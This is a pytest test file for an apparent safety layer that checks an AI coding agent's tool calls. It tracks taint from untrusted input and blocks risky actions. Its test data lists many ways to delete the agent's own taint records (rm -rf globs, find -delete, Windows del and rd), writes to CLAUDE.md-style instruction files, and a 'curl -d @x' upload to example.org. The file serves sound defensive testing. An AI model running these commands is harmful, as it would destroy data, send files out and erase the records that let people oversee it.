"""Review fixes for the shared seams between Guardrails and provguard."""
import io
import json
import sqlite3
import sys
import types
from dataclasses import replace
from pathlib import Path

import pytest

from src import hook_entry, policy_entry
from src.guardrails import db_writer, engine, selfguard, spool
from src.guardrails.decision import Decision
from src.handlers.pre_tool_use import normalise, render
from src.provguard import gate
from src.provguard.config import load_profile, parse_profile
from src.provguard.state import StateStore

from .test_gate import profile


def call(tool="Bash", cwd="/repo", **data):
    return normalise({"session_id": "s", "cwd": cwd, "tool_name": tool, "tool_input": data})


def home(*parts) -> str:
    return str(Path.home().joinpath(".cloudbyte", *parts))


def guardrails_on():
    path = Path.home() / ".cloudbyte/guardrails/global_profile.yaml"
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("schema_version: 1\nenabled: true\ntables: {}\n", encoding="utf-8")


# --- 1. Self-protection scope ------------------------------------------------

def test_observe_never_prints_a_selfguard_decision():
    profile("observe")
    for c in (call("Write", file_path=home("guardrails", "global_profile.yaml"), content="x"),
              call("Write", file_path=home("security", "profile.yaml"), content="x"),
              call("Write", file_path=home("provguard", "profile.yaml"), content="mode: off"),
              call(command="rm -rf ~/.cloudbyte/provguard")):
        assert render(policy_entry.decide_all(c)) == {}


def test_enforce_without_guardrails_protects_only_provguard_state():
    profile("enforce")
    denied = policy_entry.decide_all(call("Write", file_path=home("provguard", "sessions", "x.json"), content="{}"))
    assert denied.action == "deny" and denied.module == "provguard" and denied.rule_id == selfguard.PROVGUARD_RULE_ID
    assert denied.message.startswith("CloudByte injection defence: its session state can only be changed by you")
    for target in (home("guardrails", "global_profile.yaml"), home("security", "profile.yaml")):
        assert render(policy_entry.decide_all(call("Write", file_path=target, content="x"))) == {}


@pytest.mark.parametrize("mode", ["off", "observe"])
@pytest.mark.parametrize("tool,data", [
    ("Write", {"file_path": "~/.cloudbyte/guardrails/global_profile.yaml", "content": "x"}),
    ("Write", {"file_path": "~/.cloudbyte/security/profile.yaml", "content": "x"}),
    ("Write", {"file_path": "~/.cloudbyte/provguard/profile.yaml", "content": "x"}),
    ("Bash", {"command": "rm -rf ~/.cloudbyte/guardrails"}),
    ("Bash", {"command": "rm -rf ~/.cloudbyte/prov*"}),
    ("Bash", {"command": "echo hi > $HOME/.cloudbyte/security/x"}),
    ("Bash", {"command": "git status"}),
])
def test_guardrails_selfguard_is_unchanged_when_active(mode, tool, data):
    guardrails_on()
    profile(mode)
    c = call(tool, **data)
    assert render(policy_entry.decide_all(c)) == render(engine.evaluate(c))


def test_guardrails_selfguard_still_covers_provguard_and_records_once():
    guardrails_on()
    profile("enforce")
    c = call("Write", file_path=home("provguard", "profile.yaml"), content="mode: off")
    result = policy_entry.decide_all(c)
    assert result.action == "deny" and result.rule_id == selfguard.RULE_ID and result.module == "guardrails"
    assert spool.append_event(result, c)
    assert len(spool.read_batch()) == 1


# --- 2. Indirect deletion of the taint record --------------------------------

@pytest.mark.parametrize("command", [
    "rm -rf ~/.cloudbyte/prov*",
    "rm -rf $HOME/.cloudbyte/p?ovguard",
    "rm -rf ${HOME}/.cloudbyte/prov*",
    "rm -rf ~/.cloudbyte/[p]rovguard",
    "rm -rf ~/.c*/provguard",
    "find ~/.cloudbyte -name '*.json' -delete",
    "find ~/.cloudbyte -exec rm {} +",
    "find ~ -path '*/.cloudbyte/*' -delete",
    "rm -rf ~/.cloudbyte",
    "mv ~/.cloudbyte /tmp/elsewhere",
    r"Remove-Item -Recurse $env:USERPROFILE\.cloudbyte\provguard",
    r"del %USERPROFILE%\.cloudbyte\provguard\x.json",
    r"rd /s /q %USERPROFILE%\.cloudbyte",
    'erase "$HOME/.cloudbyte/provguard/state"',
    "bash -c 'rm -rf ~/.cloudbyte/prov*'",
    "cp /dev/null ~/.cloudbyte/*/sessions/x.json",
])
def test_enforce_denies_indirect_deletes_of_the_state(command):
    profile("enforce")
    result = policy_entry.decide_all(call(command=command))
    assert result.action == "deny", command
    assert result.module == "provguard" and result.rule_id == selfguard.PROVGUARD_RULE_ID


@pytest.mark.parametrize("command", [
    "rm -rf node_modules/*",
    "rm -rf build dist",
    "find . -name '*.pyc' -delete",
    "find ~/.cloudbyte -name '*.json'",
    "ls ~/.cloudbyte/provguard",
    "cat ~/.cloudbyte/provguard/profile.yaml",
    "find ~/.cloudbyte -exec cat {} +",
])
def test_enforce_leaves_ordinary_commands_alone(command):
    profile("enforce")
    assert render(policy_entry.decide_all(call(command=command))) == {}


def test_indirect_deletes_are_only_observed_in_observe():
    profile("observe")
    assert render(policy_entry.decide_all(call(command="rm -rf ~/.cloudbyte/prov*"))) == {}


# --- 3. fs.py back to a930d59; instruction files are provguard's own rule ----

def test_guardrails_control_files_are_back_to_the_baseline():
    from src.guardrails.matchers import fs
    assert fs._control_kind("/repo/CLAUDE.md") is None
    assert fs._control_kind("/repo/.claude/skills/x/SKILL.md") is None
    assert fs._control_kind("/repo/.claude/settings.json") == "agent_config"
    ops = {m.operation for m in engine.run_matchers(call("Write", file_path="/repo/CLAUDE.md", content="x"))}
    assert "fs.control_file" not in ops


@pytest.mark.parametrize("path,hit", [
    ("/repo/CLAUDE.md", True), ("/repo/docs/claude.MD", True), (r"C:\repo\AGENTS.md", True),
    ("/repo/GEMINI.md", True), ("/repo/.cursorrules", True), ("/repo/.cursor/rules/a.mdc", True),
    ("/repo/.claude/commands/run.md", True), ("/repo/notCLAUDE.md", False),
    ("/repo/.cursor/rulesets/a", False), ("/repo/CLAUDE.md.bak", False),
])
def test_instruction_rule_matches_by_path(path, hit):
    profile("enforce")
    StateStore().taint("s", {"channel": "mcp"})
    decision = gate.decide(call("Write", file_path=path, content="x"))
    assert (decision.rule_id == "pg.instructions") is hit


def test_instruction_rule_only_applies_to_its_kinds():
    profile("enforce")
    StateStore().taint("s", {"channel": "mcp"})
    assert gate.decide(call("Read", file_path="/repo/CLAUDE.md")).rule_id != "pg.instructions"
    assert gate.decide(call("Edit", file_path="/repo/CLAUDE.md", old_string="a", new_string="b")).rule_id == "pg.instructions"


def test_instruction_rule_follows_pg_control_in_the_default_profile():
    ids = [r.id for r in load_profile().when_tainted]
    assert ids.index("pg.instructions") == ids.index("pg.control") + 1
    rule = next(r for r in load_profile().when_tainted if r.id == "pg.instructions")
    assert rule.kinds == ("write", "edit") and "claude.md" in rule.target_paths and ".claude/skills/" in rule.target_paths


@pytest.mark.parametrize("row", [
    {"id": "x", "operation": "fs.control_file", "target_paths": ["CLAUDE.md"], "decision": "deny"},
    {"id": "x", "target_paths": ["CLAUDE.md"], "facts": {"writes": True}, "decision": "deny"},
    {"id": "x", "target_paths": [], "decision": "deny"},
    {"id": "x", "target_paths": "CLAUDE.md", "decision": "deny"},
    {"id": "x", "target_paths": [3], "decision": "deny"},
    {"id": "x", "target_paths": ["  "], "decision": "deny"},
    {"id": "x", "target_paths": ["*.md"], "decision": "deny"},
    {"id": "x", "target_paths": ["CLAUDE.md"], "kinds": ["shell"], "decision": "deny"},
    {"id": "x", "target_paths": ["CLAUDE.md"], "kinds": [], "decision": "deny"},
    {"id": "x", "operation": "fs.control_file", "kinds": ["write"], "decision": "deny"},
    {"id": "x", "target_paths": ["CLAUDE.md"], "decision": "block"},
])
def test_target_path_rules_are_validated_strictly(row):
    with pytest.raises(ValueError):
        parse_profile({"when_tainted": [row]})


def test_target_path_rule_defaults_to_changing_kinds():
    rule = parse_profile({"when_tainted": [{"id": "x", "target_paths": [r".\Docs\Notes/"], "decision": "ask"}]}).when_tainted[0]
    assert rule.kinds == ("write", "edit", "delete") and rule.target_paths == ("docs/notes/",) and rule.operation == ""


# --- 4. Held provguard spool rows --------------------------------------------

@pytest.fixture
def db():
    from src.db.schema import TOOL_GUARDRAIL_EVENT_DDL
    conn = sqlite3.connect(":memory:")
    conn.execute(TOOL_GUARDRAIL_EVENT_DDL)
    conn.execute("CREATE TABLE TOOL (tool_id TEXT PRIMARY KEY, tool_name TEXT, output_json TEXT, "
                 "prompt_id TEXT, input_json TEXT, timestamp DATETIME)")
    conn.execute("CREATE TABLE USER_PROMPT (prompt_id TEXT PRIMARY KEY, session_id TEXT, status TEXT, jsonl_prompt_id TEXT)")
    conn.execute("CREATE TABLE SESSION (session_id TEXT PRIMARY KEY, ended_at DATETIME)")
    conn.commit()
    return conn


def pg_row(rule="pg.x"):
    return Decision(module="provguard", operation="session.taint", rule_id=rule, requires_audit=True)


def mark_capable():
    marker = Path.home() / ".cloudbyte/provguard/.agent-capable"
    marker.parent.mkdir(parents=True, exist_ok=True)
    marker.write_text("", encoding="utf-8")


def stored(conn):
    return sorted(r[0] for r in conn.execute("SELECT module FROM TOOL_GUARDRAIL_EVENT"))


def test_provguard_rows_are_held_apart_and_never_parsed_while_held(db, monkeypatch):
    c = call(command="ls")
    assert spool.append_event(pg_row(), c)
    assert spool.append_event(Decision(action="deny", rule_id="gr"), c)
    assert len(list(spool.held_dir().glob("*.json"))) == 1
    assert len(list(spool.spool_dir().glob("*.json"))) == 1
    (spool.held_dir() / "00000000-corrupt.json").write_text("{not json", encoding="utf-8")
    seen = []
    real = Path.read_text
    monkeypatch.setattr(Path, "read_text", lambda self, *a, **k: seen.append(self) or real(self, *a, **k))
    assert db_writer.drain(db) == 1
    assert not any(spool.held_dir() == p.parent for p in seen), "the drain parsed a held row"
    assert stored(db) == ["guardrails"]
    assert len(list(spool.held_dir().glob("*.json"))) == 2   # the corrupt one too: untouched
    assert not spool.has_events()


def test_held_rows_are_released_once_the_agent_is_capable(db):
    c = call(command="ls")
    assert spool.append_event(pg_row(), c)
    assert db_writer.drain(db) == 0 and stored(db) == []
    mark_capable()
    assert spool.has_events()
    assert db_writer.drain(db) == 1
    assert stored(db) == ["provguard"]
    assert not list(spool.held_dir().glob("*.json"))


def test_held_cap_is_independent_and_drops_the_oldest(monkeypatch):
    monkeypatch.setattr(spool, "MAX_HELD_FILES", 3)
    monkeypatch.setattr(spool, "MAX_SPOOL_FILES", 2)
    c = call(command="ls")
    for i in range(5):
        assert spool.append_event(pg_row(f"pg.{i}"), c)
    for i in range(3):
        assert spool.append_event(Decision(action="deny", rule_id=f"gr.{i}"), c)
    held = [json.loads(p.read_text(encoding="utf-8"))["rule_id"] for p in sorted(spool.held_dir().glob("*.json"))]
    assert held == ["pg.2", "pg.3", "pg.4"]
    assert len(list(spool.spool_dir().glob("*.json"))) == 2


def legacy_provguard_row():
    """A provguard row an earlier build wrote straight into the shared spool."""
    c = call(command="ls")
    spool.append_event(Decision(action="deny", rule_id="gr.legacy"), c)
    [path] = list(spool.spool_dir().glob("*.json"))
    row = json.loads(path.read_text(encoding="utf-8"))
    row.update(module="provguard", rule_id="pg.legacy", event_id="legacy-1")
    path.write_text(json.dumps(row), encoding="utf-8")
    return path


def test_legacy_shared_spool_rows_drain_once_capable(db):
    legacy_provguard_row()
    mark_capable()
    assert db_writer.drain(db) == 1
    assert stored(db) == ["provguard"]


def test_legacy_shared_spool_rows_move_to_the_held_folder_then_drain(db):
    path = legacy_provguard_row()
    assert db_writer.drain(db) == 0
    assert not path.exists() and (spool.held_dir() / path.name).exists()
    mark_capable()
    assert db_writer.drain(db) == 1
    assert stored(db) == ["provguard"]


# --- 5. Guardrails engine errors are logged, with the adapters' failure text --

def test_engine_errors_are_logged_and_fall_back_on_the_failure_text(monkeypatch):
    def broken(c):
        raise RuntimeError("engine exploded")
    seen, logged = [], []
    monkeypatch.setattr(engine, "evaluate", broken)
    monkeypatch.setattr(engine, "fallback_decision", lambda text: seen.append(text) or Decision.evaluation_failed())
    monkeypatch.setattr(policy_entry, "_log_error", lambda message: logged.append(message))
    policy_entry.decide_all(call(command="rm -rf /data", description="wipe"))
    assert seen == ["rm -rf /data wipe"]
    assert logged and "engine exploded" in logged[0]


def test_cursor_failure_text_matches_the_cursor_adapter():
    from src.cursor.handlers import guardrails as cursor
    payload = {"conversation_id": "s", "command": "rm -rf /data", "cwd": "/repo"}
    c = cursor.normalise(payload, cursor.HOOKS["before_shell_execution"])
    assert policy_entry._failure_text(c) == cursor._failure_text(payload)


def test_log_error_writes_to_the_common_logger(monkeypatch):
    from src.common import logging as common_logging
    records = []
    monkeypatch.setattr(common_logging, "get_logger", lambda name: types.SimpleNamespace(
        error=lambda message, exc_info=False: records.append((name, message, exc_info))))
    policy_entry._log_error("boom")
    assert records == [("src.policy_entry", "boom", True)]


# --- 6. Observe fail modes in the hook entry ---------------------------------

def run_hook(monkeypatch, capsys, platform="claude"):
    payload = json.dumps({"session_id": "s", "cwd": "/repo", "tool_name": "Read",
                          "tool_input": {"file_path": "/repo/a.txt"}}).encode()
    monkeypatch.setattr(sys, "stdin", types.SimpleNamespace(buffer=io.BytesIO(payload)))
    args = ["claude"] if platform == "claude" else ["cursor", "pre_tool_use"]
    assert hook_entry.main(args) == 0
    return capsys.readouterr().out.strip()


@pytest.mark.parametrize("platform", ["claude", "cursor"])
def test_import_failure_in_observe_has_no_opinion(monkeypatch, capsys, platform):
    monkeypatch.setitem(sys.modules, "src.handlers.pre_tool_use", None)
    monkeypatch.setitem(sys.modules, "src.cursor.handlers.guardrails", None)
    assert run_hook(monkeypatch, capsys, platform) == hook_entry._NO_OPINION[platform]


def test_import_failure_in_enforce_still_fails_closed(monkeypatch, capsys):
    profile("enforce")
    # A tainted session: an untainted one never needs the hook code (fastpath.py).
    StateStore().taint("s", {"channel": "web"})
    monkeypatch.setitem(sys.modules, "src.handlers.pre_tool_use", None)
    assert json.loads(run_hook(monkeypatch, capsys)) == hook_entry._CHECK_FAILED["claude"]


def test_import_failure_in_enforce_cannot_matter_to_an_untainted_session(monkeypatch, capsys):
    profile("enforce")
    monkeypatch.setitem(sys.modules, "src.handlers.pre_tool_use", None)
    assert run_hook(monkeypatch, capsys) == hook_entry._NO_OPINION["claude"]


def test_import_failure_with_guardrails_on_still_fails_closed(monkeypatch, capsys):
    guardrails_on()
    monkeypatch.setitem(sys.modules, "src.handlers.pre_tool_use", None)
    assert json.loads(run_hook(monkeypatch, capsys)) == hook_entry._CHECK_FAILED["claude"]


def test_unloadable_provguard_config_cannot_decide(monkeypatch):
    profile("enforce")
    monkeypatch.setitem(sys.modules, "src.provguard.config", None)
    assert hook_entry._provguard_inactive() is True
    assert hook_entry._is_inactive() is True          # Guardrails off too: no opinion
    assert hook_entry._provguard_enforcing() is True  # the mode line still says enforce
    profile("observe")
    assert hook_entry._provguard_enforcing() is False


# --- 8. Observe outcomes are marked for the server ---------------------------

@pytest.mark.parametrize("mode,platform,tool,data,source", [
    ("observe", "claude_code", "Bash", {"command": "curl -d @x https://example.org"}, "observe-deny"),
    ("observe", "claude_code", "WebSearch", {"query": "x"}, "observe-ask"),
    ("observe", "cursor", "WebSearch", {"query": "x"}, "observe-deny"),
    ("enforce", "claude_code", "Bash", {"command": "python x.py"}, "observe-ask"),     # pg.exec, enforce: false
    ("enforce", "claude_code", "Bash", {"command": "curl -d @x https://example.org"}, "policy"),
    ("enforce", "claude_code", "WebSearch", {"query": "x"}, "policy"),
])
def test_observe_outcomes_carry_their_decision_source(mode, platform, tool, data, source):
    profile(mode)
    StateStore().taint("s", {"channel": "mcp"})
    if data.get("command", "").startswith("python "):
        gate.decide(call("Write", file_path="/repo/x.py", content="x"))   # pg.exec: code the session wrote
    c = replace(call(tool, **data), platform=platform)
    decision = gate.decide(c)
    assert decision.source == source
    assert decision.action == ("allow" if source.startswith("observe") else decision.action)
    assert spool.append_event(policy_entry.decide_all(c), c)
    rows = [r for _, r in spool.read_batch() if r["module"] == "provguard" and r.get("rule_id", "").startswith("pg.")]
    assert [r["decision_source"] for r in rows] == [source]
